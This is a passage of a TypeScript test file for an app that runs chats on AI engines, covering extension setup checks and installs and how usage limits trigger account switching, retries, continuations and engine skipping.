      const checks: string[] = []
      const check = async () => (checks.push('check'), { ready: true })
      const quiet: Extension = { ...tool, setup: { ...tool.setup!, check } }
      const t = open(garage, [createFakeAdapter(textScript, 0)], 'fake', TEST_STOP_GRACE_MS, ['fake'], [quiet, tester])
      // real-time: absence check: no setup check while the extension is off
      await new Promise((resolve) => setTimeout(resolve, 20))
      expect(checks).toEqual([])
      t.handle({ type: 'extension.setEnabled', extensionId: 'tool', enabled: true })
      await until(() => t.core.extensions()[0]?.setup?.status === 'ready')
      expect(checks).toEqual(['check'])
      expect(() => t.handle({ type: 'extension.install', extensionId: 'tester' })).toThrow('Tester has nothing to install')
      expect(() => t.handle({ type: 'extension.install', extensionId: 'nope' })).toThrow('Unknown extension "nope"')
    })

    it("gives a setup the extension's values, describes it by them, and checks again when one changes", async () => {
      const seen: unknown[] = []
      const picky: Extension = {
        ...tool,
        settings: [
          {
            key: 'kind',
            label: 'Kind',
            type: 'select',
            options: [
              { value: 'a', label: 'A' },
              { value: 'b', label: 'B' },
            ],
            default: 'a',
          },
        ],
        setup: {
          description: (values) => `Sets up ${values.kind}.`,
          check: async (_run, values) => (seen.push(values.kind), { ready: values.kind === 'b' }),
          install: async () => {},
        },
      }
      const t = open(tempDir(), [createFakeAdapter(textScript, 0)], 'fake', TEST_STOP_GRACE_MS, ['fake'], [picky])
      const setupOf = () => t.core.extensions()[0]!.setup!
      await until(() => setupOf().status === 'missing')
      expect(setupOf().description).toBe('Sets up a.')
      t.handle({ type: 'extension.setValue', extensionId: 'tool', key: 'kind', value: 'b' })
      await until(() => setupOf().status === 'ready')
      expect(setupOf().description).toBe('Sets up b.')
      expect(seen).toEqual(['a', 'b'])
    })

    it("hands a setup the extension's host, so it finds its own folder without an onStart", async () => {
      const dirs: string[] = []
      let installed = false
      const local: Extension = {
        ...tool,
        setup: {
          description: 'Installs into its own folder.',
          check: async (_run, _values, { host }) => (dirs.push(host.storage.dir), { ready: installed }),
          install: async (_run, _report, values, context) => {
            expect(context.values).toEqual(values)
            dirs.push(context.host.storage.dir)
            installed = true
          },
        },
      }
      const garage = tempDir()
      const t = open(garage, [createFakeAdapter(textScript, 0)], 'fake', TEST_STOP_GRACE_MS, ['fake'], [local])
      const setupOf = () => t.core.extensions()[0]!.setup!
      await until(() => setupOf().status === 'missing')
      t.handle({ type: 'extension.install', extensionId: 'tool' })
      await until(() => setupOf().status === 'ready')
      expect(local.onStart).toBeUndefined()
      expect(dirs.length).toBe(3)
      expect(new Set(dirs).size).toBe(1)
      expect(dirs[0]).toContain(garage)
    })

    it('stops a setup that runs several commands at its next one once cancelled', async () => {
      const runs: string[] = []
      let next = () => {}
      const machine: Machine = {
        ...sandboxingMachine,
        async run(command) {
          runs.push(command)
          if (command === 'step') await new Promise<void>((resolve) => (next = resolve))
          return { code: 1, stdout: '', stderr: '' }
        },
      }
      const steps: Extension = {
        ...tool,
        setup: {
          description,
          check: async (run) => ({ ready: (await run('check', [])).code === 0 }),
          async install(run) {
            for (;;) await run('step', [])
          },
        },
      }
      const adapter = createFakeAdapter(textScript, 0)
      const t = open(tempDir(), [adapter], adapter.id, TEST_STOP_GRACE_MS, [adapter.id], [steps], machine)
      const setupOf = () => t.core.extensions()[0]!.setup!
      await until(() => setupOf().status === 'missing')
      t.handle({ type: 'extension.install', extensionId: 'tool' })
      await until(() => runs.at(-1) === 'step')
      t.handle({ type: 'extension.cancelInstall', extensionId: 'tool' })
      next()
      await until(() => setupOf().status === 'missing')
      expect(setupOf().error).toBeUndefined()
      expect(runs).toEqual(['check', 'step', 'check'])
    })
  })
})

describe('usage limits', () => {
  const limitedScript: FakeStep[] = [
    { type: 'text.delta', text: 'Work' },
    { type: 'limit.reached', message: 'Out of usage', resetsAt: at },
    { type: 'text.completed', text: 'Working on it anyway' },
  ]
  type Seen = { limit: LimitReached; status?: string; host: ExtensionHost }

  // Chats whose work folder is listed wait on a permission; the rest run out of usage on every account but the API key added (api-key).
  const asking = new Set<string>()
  const byAccount = (options: SessionOptions) =>
    asking.has(basename(options.cwd))
      ? permissionScript
      : basename(options.accountDir ?? '') === 'api-key'
        ? textScript
        : limitedScript

  function setupLimits(onLimit?: (seen: Seen, t: ReturnType<typeof setup>) => void) {
    const seen: Seen[] = []
    const watcher: Extension = {
      id: 'watcher',
      name: 'Watcher',
      description: '',
      enabledByDefault: true,
      onLimitReached(limit, { host }) {
        const entry = { limit, status: statusOf(t.core, limit.chat.id), host }
        seen.push(entry)
        onLimit?.(entry, t)
      },
    }
    const t = setup(createFakeAdapter(byAccount, 0), tempDir(), TEST_STOP_GRACE_MS, [watcher])
    return { ...t, seen }
  }

  it('logs the limit and lets the turn run its course while no extension watches for limits', async () => {
    const t = setup(limitedScript, tempDir(), TEST_STOP_GRACE_MS, [])
    const chat = createChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
    await until(() => statusOf(t.core, chat.id) === 'idle')
    expect(types(entriesOf(t.core, chat.id))).toEqual([
      'user.message',
      'turn.started',
      'limit.reached',
      'text.completed',
      'turn.completed',
    ])
    expect(t.calls[0]!.interrupted).toBeUndefined()
  })

  it('stops the turn and tells each extension that watches, with the chat idle and the account it ran on', async () => {
    const t = setupLimits()
    const chat = createChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
    await until(() => t.seen.length > 0)
    expect(t.calls[0]!.interrupted).toBe(true)
    expect(t.seen).toEqual([
      {
        limit: {
          chat: { id: chat.id, name: 'Chat', engine: 'fake' },
          engine: 'fake',
          account: 'default',
          message: 'Out of usage',
          resetsAt: at,
          output: true,
        },
        status: 'idle',
        host: expect.anything(),
      },
    ])
    const end = entriesOf(t.core, chat.id).at(-1)
    expect(end).toMatchObject({ type: 'turn.completed', error: 'Out of usage' })
    expect(entriesOf(t.core, chat.id).filter((e) => e.type === 'text.completed')).toEqual([
      { at: expect.any(String), type: 'text.completed', text: 'Work' },
    ])
  })

  it("lets an extension list accounts, switch while other chats run, note it and send the message again", async () => {
    const t = setupLimits(({ limit, host }) => {
      const { accounts } = host.accounts('fake')!
      const next = accounts.find((a) => a.id !== limit.account)!
      host.useAccount('fake', next.id)
      host.note(limit.chat.id, `Switched to ${next.name}`)
      host.retry(limit.chat.id)
    })
    t.handle({ type: 'account.addApiKey', engine: 'fake', key: 'sk-spare' })
    const busy = createChat(t, { name: 'Busy' })
    const chat = createChat(t)
    asking.add(busy.id)
    t.handle({ type: 'chat.send', chatId: busy.id, text: 'Ask first' })
    // Busy waits on a permission it never gets, so it runs throughout.
    await until(() => statusOf(t.core, busy.id) === 'waiting')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'And then this' })
    const done = () => statusOf(t.core, chat.id) === 'idle' && !chatOf(t.core, chat.id)?.queue.length
    await until(() => t.seen.length > 0 && done())

    expect(t.seen[0]!.host.accounts('fake')).toEqual({
      engine: 'fake',
      active: 'api-key',
      accounts: [
        { id: 'default', name: 'default@fake.test', signedIn: true },
        { id: 'api-key', name: 'API key ending pare', signedIn: true },
      ],
    })
    expect(t.seen[0]!.host.accounts('nope')).toBeUndefined()
    const entries = entriesOf(t.core, chat.id)
    const shown = entries.flatMap((e) =>
      e.type === 'user.message' || e.type === 'extension.note' ? [`${e.type}: ${e.text}`] : [],
    )
    expect(shown).toEqual([
      'user.message: Go',
      'extension.note: Switched to API key ending pare',
      'user.message: Go',
      'user.message: And then this',
    ])
    expect(entries.at(-1)).toEqual({ at: expect.any(String), type: 'turn.completed' })
    expect(basename(t.calls.at(-1)!.options.accountDir!)).toBe('api-key')
    expect(statusOf(t.core, busy.id)).toBe('waiting')
    expect(t.calls[0]!.options.accountDir).toBeUndefined()
  })

  it('says whether the engine had done anything since the last message, counting continued turns', async () => {
    const outputs: boolean[] = []
    // The first session runs out at once, the second after a tool call, the third (a continuation) at once.
    const scripts: FakeStep[][] = [
      [],
      [{ type: 'tool.started', toolId: 't', name: 'Bash', kind: 'shell', summary: 'ls', input: {} }],
      [],
    ]
    let sessions = 0
    const limited = (): FakeStep[] => [...(scripts[sessions++] ?? []), { type: 'limit.reached', message: 'Out' }]
    const watcher: Extension = {
      id: 'w',
      name: 'W',
      description: '',
      enabledByDefault: true,
      onLimitReached({ chat, output }, { host }) {
        outputs.push(output)
        if (outputs.length === 2) host.continue(chat.id, 'Carry on')
      },
    }
    const t = setup(createFakeAdapter(limited, 0), tempDir(), TEST_STOP_GRACE_MS, [watcher])
    const chat = createChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
    await until(() => outputs.length === 1 && statusOf(t.core, chat.id) === 'idle')
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go again' })
    await until(() => outputs.length === 3 && statusOf(t.core, chat.id) === 'idle')
    expect(outputs).toEqual([false, true, true])
  })

  it('lets an extension continue a stopped turn as a turn of its own, ahead of queued messages', async () => {
    let continued = false
    const t = setupLimits(({ limit, host }) => {
      host.useAccount('fake', 'api-key')
      expect(() => host.continue(limit.chat.id, ' ')).toThrow('A continuation needs a prompt')
      continued = true
      host.continue(limit.chat.id, 'Carry on')
    })
    t.handle({ type: 'account.addApiKey', engine: 'fake', key: 'sk-spare' })
    t.handle({ type: 'account.use', engine: 'fake', accountId: 'default' })
    const chat = createChat(t)
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
    t.handle({ type: 'chat.send', chatId: chat.id, text: 'And then this' })
    await until(() => continued && t.calls.length === 3 && statusOf(t.core, chat.id) === 'idle')

    const entries = entriesOf(t.core, chat.id)
    expect(entries.flatMap((e) => (e.type === 'user.message' ? [e.text] : []))).toEqual(['Go', 'And then this'])
    // The partial reply is kept, then the continued turn's, then the queued message's.
    expect(entries.flatMap((e) => (e.type === 'text.completed' ? [e.text] : []))).toEqual(['Work', 'Hello', 'Hello'])
    expect(t.calls[1]!.prompt).toMatch(/Work[\s\S]*From Kothar:\n\nCarry on$/)
    expect(t.calls[1]!.prompt).not.toContain('New message from the user')
    expect(t.calls[2]!.prompt).toContain('New message from the user:\n\nAnd then this')
  })

  describe('host.skipEngine', () => {
    // alpha runs out of usage; beta replies. The watcher skips the used-up engine until an hour from now and carries on.
    function setupEngines() {
      const alpha = recording({ ...createFakeAdapter(limitedScript, 0), id: 'alpha' })
      const beta = recording({ ...createFakeAdapter(textScript, 0), id: 'beta' })
      const seen: { limit: LimitReached; detail?: ChatDetail }[] = []
      const watcher: Extension = {
        id: 'watcher',
        name: 'Watcher',
        description: '',
        enabledByDefault: true,
        onLimitReached(limit, { host }) {
          host.skipEngine!(limit.engine, new Date(Date.now() + 60 * 60_000).toISOString())
          seen.push({ limit, detail: host.chat(limit.chat.id) })
          if (seen.length === 1) host.continue(limit.chat.id, 'Carry on')
        },
      }
      const t = open(tempDir(), [alpha.adapter, beta.adapter], 'alpha', TEST_STOP_GRACE_MS, ['alpha', 'beta'], [mainExtension, watcher])
      return { ...t, alpha: alpha.calls, beta: beta.calls, seen }
    }

    it('carries the turn on on the next row of the list on another engine, and moves the chat there', async () => {
      const t = setupEngines()
      await t.core.refreshEngines()
      t.handle({
        type: 'models.setList',
        role: 'chat',
        models: [
          { engine: 'alpha', model: otherModel, thinking: 'high' },
          { engine: 'beta', model: otherModel, thinking: 'high' },
        ],
      })
      const chat = createChat(t)
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
      await until(() => t.beta.length === 1 && statusOf(t.core, chat.id) === 'idle')
      expect(t.seen[0]!.limit.engine).toBe('alpha')
      expect(t.seen[0]!.detail).toMatchObject({ engine: 'beta', model: otherModel })
      expect(t.seen[0]!.detail?.runEngine).toBeUndefined()
      expect(t.beta[0]!.prompt).toMatch(/From Kothar:\n\nCarry on$/)
      expect(chatOf(t.core, chat.id)).toMatchObject({ engine: 'beta', run: { engine: 'beta', model: otherModel } })
      expect(entriesOf(t.core, chat.id).flatMap((e) => (e.type === 'text.completed' ? [e.text] : []))).toEqual(['Work', 'Hello'])
    })

    it('runs a chat’s own pick on a skipped engine on its list for now, keeps the pick, and reports limits on the engine that ran', async () => {
      const t = setupEngines()
      await t.core.refreshEngines()
      t.handle({ type: 'models.setList', role: 'chat', models: [{ engine: 'beta', model: otherModel, thinking: 'high' }] })
      const chat = createChat(t)
      t.handle({ type: 'chat.setModel', chatId: chat.id, engine: 'alpha', model: otherModel })
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'Go' })
      await until(() => t.beta.length === 1 && statusOf(t.core, chat.id) === 'idle')
      expect(t.seen[0]!.detail).toMatchObject({ engine: 'alpha', runEngine: 'beta', model: otherModel })
      expect(chatOf(t.core, chat.id)).toMatchObject({ engine: 'alpha', model: otherModel, run: { engine: 'beta' } })
      // While the skip lasts, the next message goes to the list too.
      t.handle({ type: 'chat.send', chatId: chat.id, text: 'Again' })
      await until(() => t.beta.length === 2 && statusOf(t.core, chat.id) === 'idle')
      expect(t.alpha).toHaveLength(1)
    })
  })
})
